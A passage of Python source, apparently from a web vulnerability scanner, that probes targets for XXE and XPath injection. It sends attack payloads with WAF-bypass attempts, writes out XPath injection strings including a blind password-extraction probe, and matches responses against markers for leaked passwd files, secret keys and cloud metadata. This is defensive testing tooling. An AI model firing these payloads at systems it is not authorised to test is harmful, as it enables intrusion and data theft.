        'games:', 'man:', 'lp:', 'mail:', 'news:',
        '[boot loader]', '[operating systems]',
        'Windows Registry', 'HKEY_LOCAL_MACHINE',
        '<?php', '<?xml', 'DB_PASSWORD', 'SECRET_KEY',
        'java.io.FileNotFoundException',
        'No such file or directory',
        'Cannot find the declaration of element',
        'Entity not found',
        'XML parsing error',
        'DOCTYPE', 'ENTITY', 'SYSTEM',
        'Connection refused',
        'Connection timed out',
        'Unknown host',
        'ami-id', 'instance-id', 'meta-data',
        'computeMetadata', 'project-id',
        'Redis', 'MySQL', 'PostgreSQL', 'MongoDB',
    ]

    # 安全加固响应的显式拒绝语义（fail-closed：这是"未中招"的证据，不是漏洞特征）。
    # 典型：Java 禁用 DOCTYPE 后返回 "DOCTYPE is disallowed when the feature
    # http://apache.org/xml/features/disallow-doctype-decl set to true"，
    # 其中 "DOCTYPE" 字样命中过泛的 XXE_INDICATORS，曾被误判为 XXE 实锤。
    SAFE_XXE_REJECTION_MARKERS = [
        'disallow-doctype',
        'doctype is disallowed',
        'doctype is not allowed',
        'doctype is forbidden',
        'doctype disabled',
        'external entities are disabled',
        'entity expansion disabled',
        'xxe protection',
    ]

    @classmethod
    def _is_safe_xxe_rejection(cls, text: str) -> bool:
        if not text:
            return False
        t = text.lower()
        return any(m in t for m in cls.SAFE_XXE_REJECTION_MARKERS)

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        interactsh_domain = kwargs.get('interactsh_domain', None)

        if not await self._is_xml_target(url, param, normal_text, session):
            self.log_debug(f"目标 {url} 不像是 XML 接口，跳过 XXE 检测")
            return None

        payloads = self.reorder_payloads_by_param(param)

        if interactsh_domain:
            processed_payloads = []
            for payload, desc in payloads:
                if '{{interactsh-domain}}' in payload:
                    new_payload = payload.replace('{{interactsh-domain}}', interactsh_domain)
                    processed_payloads.append((new_payload, f"{desc}(外带)"))
                else:
                    processed_payloads.append((payload, desc))
            payloads = processed_payloads

        if is_static:
            payloads = payloads[:8]

        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            content_types = [
                'application/xml',
                'text/xml',
                'application/soap+xml',
                'application/x-www-form-urlencoded',
            ]

            for content_type in content_types[:2]:
                try:
                    headers = {'Content-Type': content_type}

                    if '?' in url or param:
                        attack_url = build_attack_url(url, param, payload, parsed_query)
                        resp = await async_get(attack_url, session=session, headers=headers, timeout=settings.timeout)
                    else:
                        # 尝试直接POST XML，同时也尝试JSON包裹的XML
                        resp = await async_post(
                            url,
                            data=payload,
                            headers=headers,
                            session=session,
                            timeout=settings.timeout
                        )
                        # 如果post失败，尝试JSON格式
                        if isinstance(resp, tuple) and resp[0] >= 400:
                            json_payload = {"xml": payload}
                            resp = await async_post(
                                url,
                                json=json_payload,
                                headers={'Content-Type': 'application/json'},
                                session=session,
                                timeout=settings.timeout
                            )

                    if isinstance(resp, tuple):
                        status, text = resp[0], resp[1]
                    else:
                        status, text = resp.status, await resp.text()

                    waf_type = await self.detect_waf(text)
                    if waf_type:
                        self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                        bypass_result = await self.try_waf_bypass(
                            url, param, payload, parsed_query, session,
                            waf_type, normal_resp
                        )
                        if bypass_result:
                            return bypass_result
                        continue

                    if self._has_xxe_indicator(text):
                        # 安全加固响应（显式禁用 DOCTYPE/外部实体）本身含 "DOCTYPE"
                        # 等字样，但恰是"未中招"的证据 —— fail-closed 跳过，防把
                        # 加固响应误判为 XXE 实锤。
                        if self._is_safe_xxe_rejection(text):
                            self.log_debug(
                                "响应为安全拒绝语义（DOCTYPE/外部实体被禁用），跳过 XXE 判定"
                            )
                            continue
                        evidence = self._extract_xxe_evidence(text, payload)
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XXE({desc})',
                            'engine_confidence': '高',
                            'evidence': evidence,
                            'diff_ratio': 0.5
                        }

                    if self._is_base64_content(text):
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XXE-Base64编码({desc})',
                            'engine_confidence': '高',
                            'evidence': f"检测到 Base64 编码内容: {text[:100]}...",
                            'diff_ratio': 0.5,
                            'base64_encoded': True
                        }

                    has_diff, diff_ratio = self.has_response_diff(
                        normal_resp,
                        (status, text, {}),
                        threshold=0.3
                    )
                    if has_diff and len(text) > 100:
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XXE-疑似({desc})',
                            'engine_confidence': '中',
                            'evidence': f"响应长度异常变化 {diff_ratio:.1%}",
                            'diff_ratio': diff_ratio
                        }

                except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                    self.log_debug(f"XXE 检测异常 {param}: {e}")

        return None

    async def _is_xml_target(self, url: str, param: str, normal_text: str, session) -> bool:
        xml_params = ['xml', 'data', 'payload', 'soap', 'wsdl', 'xsd', 'dtd']
        if any(p in param.lower() for p in xml_params):
            return True

        try:
            resp = await async_get(url, session=session, timeout=5)
            if isinstance(resp, tuple):
                headers = resp[2] if len(resp) > 2 else {}
            else:
                headers = resp.headers
            content_type = headers.get('Content-Type', '')
            if 'xml' in content_type.lower() or 'soap' in content_type.lower():
                return True
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")

        if normal_text and ('<?xml' in normal_text or '<soap' in normal_text.lower()):
            return True

        return False

    def _has_xxe_indicator(self, text: str) -> bool:
        text_lower = text.lower()
        for indicator in self.XXE_INDICATORS:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_xxe_evidence(self, text: str, payload: str) -> str:
        file_indicators = ['root:', 'nobody:', 'daemon:', 'bin:', 'sys:', 'games:', 'man:', 'lp:', 'mail:', 'news:']
        for indicator in file_indicators:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]

        error_indicators = ['java.io.FileNotFoundException', 'No such file', 'Connection refused']
        for indicator in error_indicators:
            if indicator in text:
                start = max(0, text.find(indicator) - 20)
                end = min(len(text), text.find(indicator) + 100)
                return text[start:end]

        return text[:200]

    def _is_base64_content(self, text: str) -> bool:
        base64_pattern = r'^[A-Za-z0-9+/=]+$'
        lines = text.split('\n')
        base64_lines = 0
        for line in lines:
            line = line.strip()
            if len(line) > 20 and re.match(base64_pattern, line):
                base64_lines += 1
                if base64_lines > 3:
                    return True
        return False

    async def check_xpath_injection(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> Optional[Dict]:
        if not await self._is_xml_target(url, param, normal_resp[1] if isinstance(normal_resp, tuple) else '', session):
            return None

        xpath_payloads = [
            ("' OR '1'='1", "XPath OR注入"),
            ("' OR 1=1 OR '1'='1", "XPath OR注入2"),
            ("' or 'a'='a", "XPath OR注入3"),
            ("']|//*|/*|//*", "XPath Union"),
            ("'] | //* | /*", "XPath Union2"),
            ("' and 1=1 and '1'='1", "XPath AND注入"),
            ("' and 1=2 and '1'='1", "XPath AND注入2"),
            ("' or position()=1", "XPath位置注入"),
            ("' or count(/*)=1", "XPath计数注入"),
            ("' or substring(//user[1]/password,1,1)='a", "XPath布尔盲注"),
        ]

        for payload, desc in xpath_payloads:
            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)
                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                xpath_errors = [
                    'XPath', 'xpath',
                    'Invalid predicate',
                    'Invalid expression',
                    'Axis name',
                    'Invalid token',
                    'Unclosed',
                ]

                for error in xpath_errors:
                    if error.lower() in text.lower():
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XPath注入({desc})',
                            'engine_confidence': '高',
                            'evidence': f"检测到 XPath 错误: {error}",
                            'diff_ratio': 0.5
                        }

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.2
                )
                if has_diff:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'XPath注入-疑似({desc})',
                        'engine_confidence': '中',
                        'evidence': f"响应长度异常变化 {diff_ratio:.1%}",
                        'diff_ratio': diff_ratio
                    }

            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"XPath 检测异常: {e}")

        return None


